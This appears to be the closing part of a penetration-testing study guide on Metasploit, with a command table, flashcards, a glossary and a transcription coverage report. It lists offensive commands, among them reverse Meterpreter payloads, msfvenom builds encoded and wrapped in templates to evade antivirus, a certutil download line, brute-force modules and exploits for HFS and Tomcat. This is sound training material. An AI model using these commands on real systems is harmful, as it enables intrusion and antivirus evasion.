set payload windows/meterpreter/reverse_tcp   staged payload         3.5
sysinfo                                       read the target        3.6
ls /usr/share/metasploit-framework/           install tree           3.7
use auxiliary/scanner/portscan/tcp            enumeration phase      3.8
sudo systemctl enable postgresql              start at boot          3.9
sudo msfdb                                    database manager       3.10
db_status                                     connection check       3.10
search cve:2017 type:exploit platform:-windows  filter search        3.11
connect -h                                    netcat help            3.12
workspace -a Name                             new workspace          3.13
db_import /root/scan1                         import nmap XML        3.14
hosts                                         list machines          3.15
services                                      list ports             3.15
db_nmap -Pn -sV -O <target>                   scan into the db       3.16
run autoroute -s <victim second address>      add a pivot route      3.18
use auxiliary/scanner/smb/smb_enumshares      list shares            3.19
set ShowFiles true                            list files too         3.19
use auxiliary/scanner/http/http_header        read headers           3.20
use auxiliary/scanner/http/dir_scanner        find directories       3.20
use auxiliary/scanner/http/files_dir          find files             3.20
set AUTH_URI /secure/                         login path             3.21
use auxiliary/scanner/http/apache_userdir_enum  find users           3.22
use auxiliary/scanner/mysql/mysql_login       mysql brute force      3.23
use auxiliary/admin/mysql/mysql_enum          mysql enumeration      3.24
loot                                          list stored files      3.25
creds                                         list credentials       3.25
load db_autopwn                               load the plugin        3.27
analyze                                       suggest exploits       3.27
vulns -p 445                                  findings for one port  3.28
msfvenom -p <payload> LHOST=x LPORT=y -f exe  build a payload        3.30
use multi/handler                             catch a payload        3.31
msfvenom --list encoders                      list encoders          3.32
-e x86/shikata_ga_nai -i 10                   encode ten times       3.32
-x installer.exe -k                           use a template         3.33
run post/windows/manage/migrate               move the session       3.34
msfconsole -r handler.rc                      run a resource script  3.35
use exploit/windows/http/rejetto_hfs_exec     HFS exploit            3.36
use auxiliary/scanner/winrm/winrm_login       WinRM credentials      3.37
use exploit/multi/http/tomcat_jsp_upload_bypass  Tomcat exploit      3.38
certutil -urlcache -f <url> <file>            download on Windows    3.39
```

### Flashcards

**1. What is MSF?**
An open-source exploitation framework with a modular design, a large
database of tested exploits, and infrastructure for every stage of a
pentest.

**2. Name the five module types.**
Exploit, payload, encoder, NOP, auxiliary.

**3. What does an exploit module do?**
Takes advantage of a vulnerability and is usually paired with a payload.

**4. What does an auxiliary module do?**
Scanning, discovery, fuzzing, and enumeration. It does not exploit.

**5. What is a payload?**
Code delivered by MSF and executed on the target after exploitation.

**6. What is an encoder for?**
Changing the payload signature to avoid signature-based antivirus.

**7. What is a NOP module for?**
Keeping payload sizes consistent and payload execution stable.

**8. What is a stager?**
The small first part of a staged payload. It opens a channel and downloads
the stage.

**9. What is a stage?**
The payload component the stager downloads and runs.

**10. Which payload name is staged?**
`windows/meterpreter/reverse_tcp`, with a slash after `meterpreter`.

**11. Which payload name is non-staged?**
`windows/meterpreter_reverse_tcp`, with an underscore.

**12. What is Meterpreter?**
An in-memory payload that gives an interactive command interpreter over the
stager socket.

**13. Which command shows the target OS in Meterpreter?**
`sysinfo`.

**14. Why migrate a session?**
So it survives the process that launched the payload closing.

**15. Where are system modules stored?**
`/usr/share/metasploit-framework/modules`.

**16. Where are user modules stored?**
`~/.msf4/modules`.

**17. What is PTES?**
The Penetration Testing Execution Standard, a published pentest
methodology.

**18. Which database does MSF use?**
PostgreSQL.

**19. What does `db_status` show?**
Whether this console is connected to the database.

**20. What does `msfdb init` do?**
Creates and initialises the database.

**21. What does `db_import` read?**
A scan file from a third-party tool, such as Nmap XML or Nessus.

**22. What does `db_nmap` do?**
Runs nmap and stores the result in the database in one step.

**23. What does `workspace -a Name` do?**
Creates a workspace and switches to it.

**24. What does the `*` in the workspace list mean?**
The current workspace.

**25. What does `platform:-windows` mean in a search?**
Exclude Windows modules.

**26. What does `connect` do that netcat cannot?**
It follows MSF's session routing, so it reaches hosts behind a pivot.

**27. What does `autoroute` do?**
Adds a route to a subnet through an existing session.

**28. Why can you not use nmap after `autoroute`?**
nmap does not read MSF's routing table. Use an MSF module or a SOCKS proxy.

**29. What does `ShowFiles true` do in `smb_enumshares`?**
Lists the files inside each share.

**30. What does `IPC$` carry?**
Named pipes for inter-process communication, not files.

**31. What does `apache_userdir_enum` find?**
Valid Linux usernames, by requesting `/~username`.

**32. What does `loot` list?**
Files and data items that modules have stored.

**33. What does `creds` list?**
Credentials found by modules, with hash type and John format.

**34. What does `analyze` do?**
Checks hosts against exploit modules and reports which are ready, without
running them.

**35. What does `vulns -p 445` show?**
Vulnerability rows that came from port 445.

**36. What does `-i 10` do in msfvenom?**
Runs the encoder ten times.

**37. What does `-x` do in msfvenom?**
Uses the given executable as a template for the payload.

**38. What does `-k` add to `-x`?**
It keeps the template program working alongside the payload.

**39. Which port does Tomcat use by default?**
TCP 8080.

**40. Which CVE is the Tomcat JSP upload flaw?**
CVE-2017-12617.

## 8. Glossary

**Auxiliary module.** A module that scans, enumerates, or fuzzes. It does
not exploit.

**Bind payload.** A payload where the target opens a port and waits for the
attacker to connect. The opposite of a reverse payload.

**Client-side attack.** An attack that makes the victim run the payload,
exploiting a person rather than a service.

**Credential.** A username and password, or a hash that can be cracked into
one.

**CVE.** Common Vulnerabilities and Exposures. A public identifier for one
security flaw.

**Database (MSF).** The PostgreSQL store that holds hosts, services,
credentials, and loot for each workspace.

**db_autopwn.** A third-party plugin that runs matching exploits against
everything in the database. Removed from the official distribution.

**db_import.** A console command that reads a scan file and stores its hosts
and services.

**db_nmap.** A console command that runs nmap and stores the result in one
step.

**db_status.** A console command that reports the database connection.

**Encoder.** A module that rewrites payload bytes to change the signature.

**Exploit module.** A module that takes advantage of a vulnerability.

**Handler.** A listener that catches a reverse payload. In MSF it is
`multi/handler`.

**HFS.** HTTP File Server. Rejetto HFS 2.3 has a remote command execution
flaw.

**IPC$.** The inter-process communication share on SMB. It carries named
pipes, not files.

**LHOST.** The address the payload calls back to. Your address.

**Loot.** Files and data that modules store in the database and on disk.

**LPORT.** The port the payload calls back to, or the port a bind payload
listens on.

**Meterpreter.** An in-memory payload with its own command interpreter.

**Migrate.** Moving a Meterpreter session into another process.

**Module.** A piece of code that MSF can load and run. There are five types.

**msfdb.** The shell script that manages the MSF database service.

**MSFcli.** The old command line interface, discontinued in 2015.

**msfvenom.** The tool that builds standalone payload files in many formats.

**NOP.** No-operation. A module that pads payloads for size and stability.

**Non-staged payload.** A payload sent in one piece with the exploit.

**Payload.** The code that runs on the target after exploitation.

**Pivot.** Using one compromised host to reach another network.

**Plugin.** Code that adds commands to the console. It reaches MSF Base
directly.

**Post exploitation.** The work done after a session is established:
enumeration, privilege escalation, persistence.

**PTES.** Penetration Testing Execution Standard. A published methodology.

**Reverse payload.** A payload where the target connects back to the
attacker.

**RHOSTS.** The target address, range, or CIDR.

**RPORT.** The target port.

**Resource script.** A text file of console commands, run with `-r`.

**Session.** An open channel to a target, created by a successful exploit.

**Signature.** A byte pattern that antivirus uses to identify a known
malicious file.

**Stage.** The payload component downloaded by a stager.

**Stager.** The small first part of a staged payload that opens the channel.

**Sysinfo.** A Meterpreter command that reports the target host, OS, and
architecture.

**Tomcat.** Apache Tomcat, a Java servlet web server on port 8080.

**VHOST.** HTTP virtual host. Set it when one address serves several sites.

**Vulns.** A console command that lists vulnerability rows found by modules.

**WinRM.** Windows Remote Management. Remote management on 5985 and 5986.

**Workspace.** A separate database namespace for one engagement.

## 9. Coverage Report

### Page map

| Page | Content | Block |
|---|---|---|
| 1 | Course topics, MSF definition | 3.1 |
| 2 | MSFcli, Armitage | 3.2 |
| 3 | Architecture diagram, module types | 3.3, 3.4 |
| 4 | Payload types, stagers, Meterpreter | 3.5, 3.6 |
| 5 | Module locations, PTES | 3.7 |
| 6 | Pentest phases, module mapping | 3.8 |
| 7 | msfdb, install steps, systemctl | 3.9 |
| 8 | msfdb help, db_ commands, search | 3.10, 3.11 |
| 9 | connect help and banner, workspaces | 3.12, 3.13 |
| 10 | workspace, hosts, nmap -oX, db_import | 3.13, 3.14 |
| 11 | hosts, services, db_nmap | 3.15, 3.16 |
| 12 | Auxiliary modules, lab path, xoda | 3.17 |
| 13 | ifconfig, autoroute, portscan | 3.18 |
| 14 | smb_enumshares, http_header, dir_scanner | 3.19, 3.20 |
| 15 | http_login, apache_userdir_enum, search | 3.21, 3.22 |
| 16 | mysql_login, mysql_enum info | 3.23, 3.24 |
| 17 | schemadump, loot, creds, SMTP | 3.25, 3.26 |
| 18 | db_autopwn install, load, analyze, vulns | 3.27 |
| 19 | vulns -p 445, client-side attacks | 3.28, 3.29 |
| 20 | msfvenom, x86/x64/elf, multi/handler | 3.30, 3.31 |
| 21 | Encoding, encoders list, shikata, -i 10 | 3.32 |
| 22 | -x template, handler run, sysinfo, migrate | 3.33, 3.34 |
| 23 | Resource scripts, handler.rc | 3.35 |
| 24 | HFS, WinRM theory | 3.36, 3.37 |
| 25 | WinRM continued, Tomcat theory | 3.37, 3.38 |
| 26 | Tomcat CVE, module options | 3.38 |
| 27 | msfvenom, SimpleHTTPServer, certutil | 3.39 |

### [UNCLEAR] items

1. **Page 9, `connect 192.168.2.1 80`.** The HTTP response banner is not
   legible. Only the fragment `Via: 10.10.10.5:467479` is readable. The
   port number in that fragment is above the valid range, so it is probably
   a misread. Best reading: a proxy header showing a proxy at
   10.10.10.5. Uncertain.
2. **Page 2, Armitage screenshot.** The graph view has no legible prose.
   The host addresses 192.168.1.201, 192.168.1.205, and 192.168.1.204 are
   readable, and each node has a session label. The label text is not
   legible.
3. **Page 6, phase diagram.** A circular graphic with curved labels. The
   phases are taken from the table on the same page, which is legible.
4. **Page 5, PTES book cover.** A graphic. Only the title "The Penetration
   Testing Execution Standard (PTES)" and the word "Automation Framework"
   are legible.
5. **Page 12, lab diagram.** Only the labels "Switch" and two "Target"
   boxes are legible. No addresses are printed.
6. **Page 15, `http_login`.** The capture ends at `set AUTH_URI /secure/`.
   The `run` and its output are not in the notes.
7. **Page 16, `mysql_login`.** The capture ends at `set VERBOSE false`. The
   `run` and its output are not in the notes.
8. **Page 18, `db_autopwn`.** The command is typed but the usage text is
   not captured.
9. **Page 20, `msfvenom --list formats`.** The command is captured as a
   one-line strip. The format list is not in the notes.
10. **Page 22, second `sysinfo`.** The capture is cut off after
    `Architecture : x64`.

### Items to double check

1. **Page 9, `Via: 10.10.10.5:467479`.** A TCP port cannot exceed 65535.
   The value is reproduced as printed and flagged. Check the original
   screenshot if this matters.
2. **Page 22, `winrar.exe` missing from `ls`.** The command writes
   `~/Desktop/Windows_Payloads/winrar.exe`, but the `ls` on the same page
   lists only `encodedx86.exe`, `payloadx64.exe`, and `payloadx86.exe`.
   Page 23 shows `winrar.exe` present. The listing was probably taken
   before the write finished.
3. **Page 20, exe sizes.** The x86 payload produces a 73802-byte exe and
   the x64 payload produces a 7168-byte exe. The difference is the
   template, not the payload. The values are reproduced as printed.
4. **Page 21, encoded exe size.** The encoded payload is 381 bytes but the
   exe is still 73802 bytes, the same as the unencoded build. That is
   consistent with a fixed template, but it means the file size tells you
   nothing about the payload size.
5. **Page 18 and page 19, different scans.** `analyze` on page 18 reports
   three modules for 10.10.10.4, and `vulns` on page 18 shows one finding.
   Page 19 shows two findings for the same host. These are different scans
   at different times, not a contradiction.
6. **Page 26, target address.** `RHOSTS 10.2.20.126` on the Tomcat page
   while pages 20 to 22 use 10.10.10.x. These are different lab
   environments, not a typo.
7. **Page 27, attacker address.** `LHOST=10.10.5.4` on the certutil page
   while pages 20 to 22 use `LHOST=10.10.10.5`. Again a different lab
   environment. The prompt on page 27 is `root@attackdefense`, not
   `kali@kali`.
8. **Page 7, service status bullet.** The real output starts with a
   coloured service-state glyph. It is rendered as `*` in this guide to
   keep the text ASCII.
9. **Page 15, search table.** The capture prints a `Disclosure Date` column
   and a long description column. The descriptions are shortened in block
   3.22 to fit the table width. The module names are exact.
10. **Page 17, loot path.** The full path is 84 characters and is split at
    the directory boundary in block 3.25. The timestamp and filename are
    exact.

### Coverage confirmation

Every page from 1 to 27 is mapped to at least one block. Every screenshot
block `[1]` to `[6]` on every page is accounted for. Every IP address,
port, path, username, hash, and file size is reproduced as printed, with
the ten exceptions above flagged rather than corrected.

Long console lines are wrapped at a space to fit the page width. The
capture prints each of them on one line. Wide console tables are shown
with the empty columns removed and the padding reduced.

The module's eight course topics are all covered: the introduction in 3.1,
the fundamentals in 3.2 to 3.10, information gathering and enumeration in
3.11 to 3.26, vulnerability scanning in 3.27 and 3.28, client-side attacks
in 3.29 to 3.35, host and service exploitation in 3.36 to 3.39, and the GUI
material in 3.2.

Part 2 of this module continues from here.
